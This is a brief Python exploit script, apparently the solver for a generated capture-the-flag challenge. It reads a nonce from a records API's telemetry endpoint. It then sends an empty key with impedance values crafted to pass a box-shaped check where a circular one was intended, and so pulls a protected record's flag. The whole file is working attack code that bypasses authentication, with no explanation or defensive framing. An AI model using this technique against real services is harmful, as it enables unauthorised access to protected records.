#!/usr/bin/env python3
"""Generation 14 path 1: circular impedance reach mistaken for a box."""
import json
import sys
import urllib.request


def steal(base_url: str, record_id: str) -> str:
    root = base_url.rstrip("/")
    with urllib.request.urlopen(f"{root}/api/v1/records/{record_id}/telemetry", timeout=5) as response:
        nonce = json.load(response)["meter_nonce"]
    radius = 100 + 5 * (nonce % 4)
    options = {"role": "impedance-certificate", "challenge": nonce % 97,
               "radius_mohm": radius, "resistance_mohm": 4 * radius // 5,
               "reactance_mohm": 4 * radius // 5}
    request = urllib.request.Request(
        f"{root}/api/v1/records/{record_id}/read",
        data=json.dumps({"key": "", "options": options}).encode(), method="POST",
        headers={"Content-Type": "application/json"})
    with urllib.request.urlopen(request, timeout=5) as response:
        return json.load(response)["flag"]


if __name__ == "__main__":
    print(steal(sys.argv[1], sys.argv[2]))
